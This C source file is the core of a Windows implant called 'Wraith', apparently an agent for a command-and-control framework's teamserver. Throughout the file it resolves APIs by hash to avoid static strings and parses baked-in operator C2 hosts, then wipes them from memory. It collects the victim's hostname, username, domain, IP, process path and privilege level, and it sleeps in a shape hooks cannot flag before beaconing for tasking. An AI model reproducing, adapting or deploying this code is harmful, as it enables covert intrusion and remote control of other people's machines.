#include <Wraith.h>

/* inside this file the macro is dropped so the assignments and the
 * direct accesses compile against the variable itself */
#undef Instance

static PINSTANCE InstancePtr = NULL;

PINSTANCE WraithInstanceGet( VOID )
{
    return InstancePtr;
}

#define Instance InstancePtr

/*!
 *  the baked in config blob. emitted by the teamserver payload builder.
 *  stays read only. the working copy lives on the heap so the image
 *  itself never has to be writable after init
 */
SEC_DATA BYTE AgentConfig[] = CONFIG_BYTES;

/*!
 *  entry point. either called by the loader stub straight into the dll
 *  entry, through our own thread started from DllMain or at offset zero
 *  of the flat pic blob.
 *
 *  the instance lives on the heap. the only writes into the image itself
 *  happen while this function runs, so a loader that hands us read +
 *  execute only still works: the writable span the extractor baked into
 *  the entry stub gets flipped to readwrite for the duration of the init
 *  and back to the original protection afterwards. no page that holds
 *  code ever gets a writable protection.
 */
VOID WraithMain(
    IN PVOID ModuleInst,
    IN UINT64 DataOffset,
    IN UINT64 DataLength
) {
    BOOL ( WINAPI *VirtualProtectFn ) ( PVOID, SIZE_T, DWORD, PDWORD ) = NULL;
    PVOID ( WINAPI *LocalAllocFn ) ( UINT, SIZE_T ) = NULL;
    PVOID  Kernel32    = NULL;
    DWORD  OldProtect  = 0;
    BOOL   Flipped     = FALSE;

    Kernel32 = LdrModulePeb( H_MODULE_KERNEL32 );
    if ( ! Kernel32 ) {
        return;
    }

    if ( DataLength > 0 ) {
        VirtualProtectFn = LdrFunctionAddr( Kernel32, H_FUNC_VIRTUALPROTECT );
        if ( VirtualProtectFn != NULL &&
             VirtualProtectFn( ( PBYTE ) ModuleInst + DataOffset, ( SIZE_T ) DataLength, PAGE_READWRITE, &OldProtect ) ) {
            Flipped = TRUE;
        }
    }

    LocalAllocFn = LdrFunctionAddr( Kernel32, H_FUNC_LOCALALLOC );
    if ( ! LocalAllocFn ) {
        return;
    }

    Instance = LocalAllocFn( LPTR, sizeof( INSTANCE ) );
    if ( ! Instance ) {
        return;
    }

    CommandsInit();

    WraithInit( ModuleInst );

    if ( Flipped ) {
        VirtualProtectFn( ( PBYTE ) ModuleInst + DataOffset, ( SIZE_T ) DataLength, OldProtect, &OldProtect );
    }

    WraithRoutine();
}

VOID WraithInit(
    IN PVOID ModuleInst
) {
    PROCESS_BASIC_INFORMATION ProcInfo    = { 0 };
    NTSTATUS                  NtStatus    = 0;

    Instance->Teb = NtCurrentTeb();

    /* the two modules that are always mapped: ntdll and kernel32 */
    Instance->Modules.Ntdll    = LdrModulePeb( H_MODULE_NTDLL );
    Instance->Modules.Kernel32 = LdrModulePeb( H_MODULE_KERNEL32 );

    /* ntdll */
    Instance->Win32.LdrLoadDll                  = LdrFunctionAddr( Instance->Modules.Ntdll, H_FUNC_LDRLOADDLL );
    Instance->Win32.LdrGetProcedureAddress      = LdrFunctionAddr( Instance->Modules.Ntdll, H_FUNC_LDRGETPROCEDUREADDRESS );
    Instance->Win32.RtlAllocateHeap            = LdrFunctionAddr( Instance->Modules.Ntdll, H_FUNC_RTLALLOCATEHEAP );
    Instance->Win32.RtlFreeHeap                = LdrFunctionAddr( Instance->Modules.Ntdll, H_FUNC_RTLFREEHEAP );
    Instance->Win32.RtlRandomEx                = LdrFunctionAddr( Instance->Modules.Ntdll, H_FUNC_RTLRANDOMEX );
    Instance->Win32.RtlGetVersion              = LdrFunctionAddr( Instance->Modules.Ntdll, H_FUNC_RTLGETVERSION );
    Instance->Win32.RtlExitUserThread           = LdrFunctionAddr( Instance->Modules.Ntdll, H_FUNC_RTLEXITUSERTHREAD );
    Instance->Win32.RtlExitUserProcess         = LdrFunctionAddr( Instance->Modules.Ntdll, H_FUNC_RTLEXITUSERPROCESS );
    Instance->Win32.NtQueryInformationProcess   = LdrFunctionAddr( Instance->Modules.Ntdll, H_FUNC_NTQUERYINFORMATIONPROCESS );

    /* kernel32 */
    Instance->Win32.LocalAlloc                 = LdrFunctionAddr( Instance->Modules.Kernel32, H_FUNC_LOCALALLOC );
    Instance->Win32.LocalReAlloc               = LdrFunctionAddr( Instance->Modules.Kernel32, H_FUNC_LOCALREALLOC );
    Instance->Win32.LocalFree                  = LdrFunctionAddr( Instance->Modules.Kernel32, H_FUNC_LOCALFREE );
    Instance->Win32.GetComputerNameExA         = LdrFunctionAddr( Instance->Modules.Kernel32, H_FUNC_GETCOMPUTERNAMEEXA );
    Instance->Win32.CreateThread               = LdrFunctionAddr( Instance->Modules.Kernel32, H_FUNC_CREATETHREAD );
    Instance->Win32.CloseHandle                = LdrFunctionAddr( Instance->Modules.Kernel32, H_FUNC_CLOSEHANDLE );
    Instance->Win32.WaitForSingleObjectEx      = LdrFunctionAddr( Instance->Modules.Kernel32, H_FUNC_WAITFORSINGLEOBJECTEX );
    Instance->Win32.GetLocalTime               = LdrFunctionAddr( Instance->Modules.Kernel32, H_FUNC_GETLOCALTIME );
    Instance->Win32.GetSystemTimeAsFileTime    = LdrFunctionAddr( Instance->Modules.Kernel32, H_FUNC_GETSYSTEMTIMEASFILETIME );

    /* everything else gets loaded on demand. none of the names end up as
     * static strings in the image, see LdrModuleLoad */
    Instance->Modules.Advapi32 = LdrModuleLoad( "Advapi32" );
    Instance->Modules.Iphlpapi = LdrModuleLoad( "Iphlpapi" );
    Instance->Modules.WinHttp = LdrModuleLoad( "WinHttp" );

    if ( Instance->Modules.Advapi32 ) {
        Instance->Win32.GetUserNameA         = LdrFunctionAddr( Instance->Modules.Advapi32, H_FUNC_GETUSERNAMEA );
        Instance->Win32.OpenProcessToken     = LdrFunctionAddr( Instance->Modules.Advapi32, H_FUNC_OPENPROCESSTOKEN );
        Instance->Win32.GetTokenInformation  = LdrFunctionAddr( Instance->Modules.Advapi32, H_FUNC_GETTOKENINFORMATION );
    }

    if ( Instance->Modules.Iphlpapi ) {
        Instance->Win32.GetAdaptersInfo     = LdrFunctionAddr( Instance->Modules.Iphlpapi, H_FUNC_GETADAPTERSINFO );
    }

    if ( Instance->Modules.WinHttp ) {
        Instance->Win32.WinHttpOpen             = LdrFunctionAddr( Instance->Modules.WinHttp, H_FUNC_WINHTTPOPEN );
        Instance->Win32.WinHttpConnect          = LdrFunctionAddr( Instance->Modules.WinHttp, H_FUNC_WINHTTPCONNECT );
        Instance->Win32.WinHttpOpenRequest     = LdrFunctionAddr( Instance->Modules.WinHttp, H_FUNC_WINHTTPOPENREQUEST );
        Instance->Win32.WinHttpSetOption        = LdrFunctionAddr( Instance->Modules.WinHttp, H_FUNC_WINHTTPSETOPTION );
        Instance->Win32.WinHttpAddRequestHeaders = LdrFunctionAddr( Instance->Modules.WinHttp, H_FUNC_WINHTTPADDREQUESTHEADERS );
        Instance->Win32.WinHttpSendRequest     = LdrFunctionAddr( Instance->Modules.WinHttp, H_FUNC_WINHTTPSENDREQUEST );
        Instance->Win32.WinHttpReceiveResponse = LdrFunctionAddr( Instance->Modules.WinHttp, H_FUNC_WINHTTPRECEIVERESPONSE );
        Instance->Win32.WinHttpReadData        = LdrFunctionAddr( Instance->Modules.WinHttp, H_FUNC_WINHTTPREADDATA );
        Instance->Win32.WinHttpQueryHeaders    = LdrFunctionAddr( Instance->Modules.WinHttp, H_FUNC_WINHTTPQUERYHEADERS );
        Instance->Win32.WinHttpCloseHandle      = LdrFunctionAddr( Instance->Modules.WinHttp, H_FUNC_WINHTTPCLOSEHANDLE );
    }

    /* session information */
    Instance->Session.AgentID    = RandomNumber32();
    Instance->Session.ModuleBase = ModuleInst;
    Instance->Session.PID        = ( DWORD ) ( ULONG_PTR ) Instance->Teb->ClientId.UniqueProcess;
    Instance->Session.TID        = ( DWORD ) ( ULONG_PTR ) Instance->Teb->ClientId.UniqueThread;

#ifdef _WIN64
    Instance->Session.OS_Arch    = PROCESSOR_ARCHITECTURE_AMD64;
#else
    Instance->Session.OS_Arch    = PROCESSOR_ARCHITECTURE_INTEL;
#endif

    if ( NT_SUCCESS( NtStatus = Instance->Win32.NtQueryInformationProcess(
            NtCurrentProcess(),
            0, /* ProcessBasicInformation */
            & ProcInfo,
            sizeof( ProcInfo ),
            NULL
    ) ) ) {
        Instance->Session.PPID = ( DWORD ) ( ULONG_PTR ) ProcInfo.InheritedFromUniqueProcessId;
    }

    /* parse the baked in config */
    WraithConfig();

    /* refuse to run if the kill date has already passed */
    if ( ReachedKillDate() ) {
        Instance->Win32.RtlExitUserThread( 0 );
    }

    /* build the register package. it gets kept around since we need it
     * again on every reconnect */
    WraithMetaData( & Instance->MetaData, TRUE );
}

/*!
 *  parse the config blob the builder baked into us at generate time.
 *  same layout the demon config uses for the listener part so the teamserver
 *  builder can reuse its own packing code.
 */
VOID WraithConfig( VOID )
{
    PARSER  Parser     = { 0 };
    UINT32  Length     = 0;
    PWCHAR  Buffer     = NULL;
    PBYTE   ConfigCopy = NULL;
    INT     I          = 0;

    /* parse from a heap copy. the baked in copy stays read only so the
     * blob never has to be writable */
    ConfigCopy = Instance->Win32.LocalAlloc( LPTR, sizeof( AgentConfig ) );
    if ( ! ConfigCopy ) {
        return;
    }

    MemCopy( ConfigCopy, AgentConfig, sizeof( AgentConfig ) );

    ParserNew( & Parser, ConfigCopy, sizeof( AgentConfig ) );

    /* core config */
    Instance->Config.Sleeping = ParserGetInt32( & Parser );
    Instance->Config.Jitter   = ParserGetInt32( & Parser );

    /* listener config. the blob carries everything the listener knows
     * about itself so the agent does not need any operator input */
    Instance->Config.Transport.KillDate     = ParserGetInt64( & Parser );
    Instance->Config.Transport.WorkingHours = ParserGetInt32( & Parser );

    /* method. the wraith only speaks POST so it just gets parsed */
    Buffer = ParserGetWString( & Parser, & Length );

    /* host rotation. ignored, we pick a random host every request anyway */
    ParserGetInt32( & Parser );

    /* hosts */
    Instance->Config.Transport.NumHosts = ParserGetInt32( & Parser );

    if ( Instance->Config.Transport.NumHosts )
    {
        PHOST_DATA HostList = NULL;
        PHOST_DATA Host     = NULL;

        for ( I = 0; I < Instance->Config.Transport.NumHosts; I++ )
        {
            PWCHAR Host    = NULL;
            PWCHAR HostNm  = NULL;

            Host = Instance->Win32.LocalAlloc( LPTR, sizeof( HOST_DATA ) );
            if ( ! Host ) {
                break;
            }

            /* the parser hands out pointers into its own buffer so copy
             * everything out before it gets destroyed */
            HostNm = ParserGetWString( & Parser, & Length );
            if ( HostNm && Length )
            {
                ( ( PHOST_DATA ) Host )->Host = Instance->Win32.LocalAlloc( LPTR, Length + sizeof( WCHAR ) );
                MemCopy( ( ( PHOST_DATA ) Host )->Host, HostNm, Length );
            }

            ( ( PHOST_DATA ) Host )->Port = ParserGetInt32( & Parser );

            if ( ! HostList ) {
                Instance->Config.Transport.Hosts = ( PHOST_DATA ) Host;
                HostList                          = ( PHOST_DATA ) Host;
            } else {
                HostList->Next = ( PHOST_DATA ) Host;
                HostList       = ( PHOST_DATA ) Host;
            }
        }
    }

    Instance->Config.Transport.Secure = ParserGetInt32( & Parser );

    /* user agent */
    Buffer = ParserGetWString( & Parser, & Length );
    if ( Buffer && Length )
    {
        Instance->Config.Transport.UserAgent = Instance->Win32.LocalAlloc( LPTR, Length );
        MemCopy( Instance->Config.Transport.UserAgent, Buffer, Length );
    }

    /* headers */
    I = ParserGetInt32( & Parser );
    if ( I > 0 )
    {
        Instance->Config.Transport.Headers = Instance->Win32.LocalAlloc( LPTR, sizeof( LPWSTR ) * ( ( I + 1 ) * 2 ) );

        for ( INT J = 0; J < I; J++ )
        {
            Buffer = ParserGetWString( & Parser, & Length );
            if ( ! Buffer || ! Length ) {
                continue;
            }

            Instance->Config.Transport.Headers[ J ] = Instance->Win32.LocalAlloc( LPTR, Length );
            MemCopy( Instance->Config.Transport.Headers[ J ], Buffer, Length );
        }
    }

    /* uris */
    I = ParserGetInt32( & Parser );
    if ( I > 0 )
    {
        Instance->Config.Transport.Uris = Instance->Win32.LocalAlloc( LPTR, sizeof( LPWSTR ) * ( ( I + 1 ) * 2 ) );

        for ( INT J = 0; J < I; J++ )
        {
            Buffer = ParserGetWString( & Parser, & Length );
            if ( ! Buffer || ! Length ) {
                continue;
            }

            Instance->Config.Transport.Uris[ J ] = Instance->Win32.LocalAlloc( LPTR, Length );
            MemCopy( Instance->Config.Transport.Uris[ J ], Buffer, Length );
        }
    }

    /* proxy. the url is the only part we care about, credentials get
     * resolved by the system through the url */
    if ( ParserGetInt32( & Parser ) )
    {
        Instance->Config.Transport.Proxy.Enabled = TRUE;

        Buffer = ParserGetWString( & Parser, & Length );
        if ( Buffer && Length )
        {
            Instance->Config.Transport.Proxy.Url = Instance->Win32.LocalAlloc( LPTR, Length );
            MemCopy( Instance->Config.Transport.Proxy.Url, Buffer, Length );
        }

        /* username + password. parsed but unused */
        ParserGetWString( & Parser, & Length );
        ParserGetWString( & Parser, & Length );
    }

    ParserDestroy( &Parser );

    /* wipe the working copy. it contains the operator infrastructure */
    MemZero( ConfigCopy, sizeof( AgentConfig ) );
    Instance->Win32.LocalFree( ConfigCopy );
}

/*!
 *  build the register package. this is the first thing the teamserver
 *  ever sees from us.
 */
VOID WraithMetaData(
    IN OUT PPACKAGE* MetaData,
    IN     BOOL      Header
) {
    PVOID            Data      = NULL;
    PIP_ADAPTER_INFO Adapter   = NULL;
    OSVERSIONINFOEXW OsVersion = { 0 };
    DWORD            dwLength  = 0;

    if ( Header )
    {
        *MetaData = PackageCreateWithMetaData( DEMON_INITIALIZE );

        /* keep the package around. we need it again on every reconnect */
        ( *MetaData )->Destroy = FALSE;
    }

    /* create the aes keys on first use */
    if ( ! Instance->Config.AES.Key && ! Instance->Config.AES.IV )
    {
        Instance->Config.AES.Key = Instance->Win32.LocalAlloc( LPTR, 32 );
        Instance->Config.AES.IV  = Instance->Win32.LocalAlloc( LPTR, 16 );

        for ( SHORT i = 0; i < 32; i++ ) {
            Instance->Config.AES.Key[ i ] = ( BYTE ) RandomNumber32();
        }

        for ( SHORT i = 0; i < 16; i++ ) {
            Instance->Config.AES.IV[ i ] = ( BYTE ) RandomNumber32();
        }
    }

    /* aes key + iv travel in the clear inside the encrypted session body */
    PackageAddPad( *MetaData, ( PCHAR ) Instance->Config.AES.Key, 32 );
    PackageAddPad( *MetaData, ( PCHAR ) Instance->Config.AES.IV,  16 );

    /* session id */
    PackageAddInt32( *MetaData, Instance->Session.AgentID );

    /* hostname */
    dwLength = 0;
    if ( ! Instance->Win32.GetComputerNameExA( ComputerNameNetBIOS, NULL, & dwLength ) )
    {
        if ( ( Data = Instance->Win32.LocalAlloc( LPTR, dwLength ) ) )
        {
            if ( Instance->Win32.GetComputerNameExA( ComputerNameNetBIOS, Data, & dwLength ) ) {
                PackageAddBytes( *MetaData, Data, dwLength );
            } else {
                PackageAddInt32( *MetaData, 0 );
            }

            DATA_FREE( Data, dwLength );
        }
        else {
            PackageAddInt32( *MetaData, 0 );
        }
    }
    else {
        PackageAddInt32( *MetaData, 0 );
    }

    /* username */
    dwLength = 0;
    if ( Instance->Win32.GetUserNameA && ! Instance->Win32.GetUserNameA( NULL, & dwLength ) )
    {
        if ( ( Data = Instance->Win32.LocalAlloc( LPTR, dwLength ) ) )
        {
            if ( Instance->Win32.GetUserNameA( Data, & dwLength ) ) {
                PackageAddBytes( *MetaData, Data, dwLength );
            } else {
                PackageAddInt32( *MetaData, 0 );
            }

            DATA_FREE( Data, dwLength );
        }
        else {
            PackageAddInt32( *MetaData, 0 );
        }
    }
    else {
        PackageAddInt32( *MetaData, 0 );
    }

    /* domain */
    dwLength = 0;
    if ( ! Instance->Win32.GetComputerNameExA( ComputerNameDnsDomain, NULL, & dwLength ) )
    {
        if ( ( Data = Instance->Win32.LocalAlloc( LPTR, dwLength ) ) )
        {
            if ( Instance->Win32.GetComputerNameExA( ComputerNameDnsDomain, Data, & dwLength ) ) {
                PackageAddBytes( *MetaData, Data, dwLength );
            } else {
                PackageAddInt32( *MetaData, 0 );
            }

            DATA_FREE( Data, dwLength );
        }
        else {
            PackageAddInt32( *MetaData, 0 );
        }
    }
    else {
        PackageAddInt32( *MetaData, 0 );
    }

    /* internal ip */
    dwLength = 0;
    if ( Instance->Win32.GetAdaptersInfo && Instance->Win32.GetAdaptersInfo( NULL, & dwLength ) )
    {
        if ( ( Adapter = Instance->Win32.LocalAlloc( LPTR, dwLength ) ) )
        {
            if ( Instance->Win32.GetAdaptersInfo( Adapter, & dwLength ) == NO_ERROR ) {
                PackageAddString( *MetaData, Adapter->IpAddressList.IpAddress.String );
            } else {
                PackageAddInt32( *MetaData, 0 );
            }

            DATA_FREE( Adapter, dwLength );
        }
        else {
            PackageAddInt32( *MetaData, 0 );
        }
    }
    else {
        PackageAddInt32( *MetaData, 0 );
    }

    /* process path */
    if ( Instance->Teb->ProcessEnvironmentBlock->ProcessParameters )
    {
        PackageAddWString( *MetaData, ( ( PRTL_USER_PROCESS_PARAMETERS ) Instance->Teb->ProcessEnvironmentBlock->ProcessParameters )->ImagePathName.Buffer );
    }
    else {
        PackageAddInt32( *MetaData, 0 );
    }

    PackageAddInt32( *MetaData, Instance->Session.PID );
    PackageAddInt32( *MetaData, Instance->Session.TID );
    PackageAddInt32( *MetaData, Instance->Session.PPID );
    PackageAddInt32( *MetaData, PROCESS_AGENT_ARCH );
    PackageAddInt32( *MetaData, WraithIsElevated( ) );
    PackageAddInt64( *MetaData, U_PTR( Instance->Session.ModuleBase ) );

    /* os info */
    OsVersion.dwOSVersionInfoSize = sizeof( OsVersion );
    Instance->Win32.RtlGetVersion( & OsVersion );

    PackageAddInt32( *MetaData, OsVersion.dwMajorVersion    );
    PackageAddInt32( *MetaData, OsVersion.dwMinorVersion    );
    PackageAddInt32( *MetaData, OsVersion.wProductType      );
    PackageAddInt32( *MetaData, OsVersion.wServicePackMajor );
    PackageAddInt32( *MetaData, OsVersion.dwBuildNumber     );
    PackageAddInt32( *MetaData, Instance->Session.OS_Arch   );

    /* implant info */
    PackageAddInt32( *MetaData, Instance->Config.Sleeping );
    PackageAddInt32( *MetaData, Instance->Config.Jitter );
    PackageAddInt64( *MetaData, Instance->Config.Transport.KillDate );
    PackageAddInt32( *MetaData, Instance->Config.Transport.WorkingHours );
}

DWORD WraithIsElevated( VOID )
{
    HANDLE Token        = NULL;
    DWORD  ReturnLength = 0;
    DWORD  Elevated     = 0;
    struct {
        DWORD TokenIsElevated;
    } Elevation = { 0 };

    if ( ! Instance->Win32.OpenProcessToken || ! Instance->Win32.GetTokenInformation ) {
        return 0;
    }

    if ( ! Instance->Win32.OpenProcessToken( NtCurrentProcess(), TOKEN_QUERY, & Token ) ) {
        return 0;
    }

    if ( Instance->Win32.GetTokenInformation( Token, TokenElevation, & Elevation, sizeof( Elevation ), & ReturnLength ) ) {
        Elevated = Elevation.TokenIsElevated;
    }

    Instance->Win32.CloseHandle( Token );

    return Elevated;
}

/*!
 *  the park. a finite wait on the never signaled pseudo handle. that's
 *  the shape userland hooks can see and mask so no forged context is ever
 *  needed. keep it that way.
 */
VOID WraithSleep( VOID )
{
    DWORD Delay  = Instance->Config.Sleeping * 1000;
    DWORD Jitter = Instance->Config.Jitter;

    if ( Jitter && Delay )
    {
        DWORD Range = ( Delay * 2 * Jitter ) / 100;

        Delay = ( Delay * ( 100 - Jitter ) ) / 100;

        if ( Range ) {
            Delay += RandomNumber32() % Range;
        }
    }

    Instance->Win32.WaitForSingleObjectEx( NtCurrentProcess(), Delay, FALSE );
}

BOOL InWorkingHours( VOID )
{
    SYSTEMTIME SystemTime  = { 0 };
    UINT32     WorkingHours = Instance->Config.Transport.WorkingHours;
    WORD       StartHour    = 0;
    WORD       StartMinute  = 0;
    WORD       EndHour      = 0;
    WORD       EndMinute    = 0;

    /* if working hours is not set we are always inside them */
    if ( ! ( ( WorkingHours >> 22 ) & 1 ) ) {
        return TRUE;
    }

    StartHour   = ( WorkingHours >> 17 ) & 0b011111;
    StartMinute = ( WorkingHours >> 11 ) & 0b111111;
    EndHour     = ( WorkingHours >>  6 ) & 0b011111;
    EndMinute   = ( WorkingHours >>  0 ) & 0b111111;

    Instance->Win32.GetLocalTime( & SystemTime );

    if ( SystemTime.wHour < StartHour || SystemTime.wHour > EndHour ) {
        return FALSE;
    }

    if ( SystemTime.wHour == StartHour && SystemTime.wMinute < StartMinute ) {
        return FALSE;
    }

    if ( SystemTime.wHour == EndHour && SystemTime.wMinute > EndMinute ) {
        return FALSE;
    }

    return TRUE;
}

BOOL ReachedKillDate( VOID )
{
    return Instance->Config.Transport.KillDate && GetSystemFileTime() >= Instance->Config.Transport.KillDate;
}

VOID WraithRoutine( VOID )
{
    for ( ;; )
    {
        if ( ! Instance->Session.Connected )
        {
            /* register or re-register. the register package gets kept
             * around so a reconnect just sends it again */
            if ( ! TransportInit() ) {
                /* the listener is not up yet or we lost it. park and retry */
                PRINTF( "register failed. parking\n" )
                WraithSleep();
                continue;
            }

            PRINTF( "registered\n" )
        }

        /* runs until the connection breaks or we get tasked to exit */
        CommandDispatcher();

        Instance->Session.Connected = FALSE;
    }
}
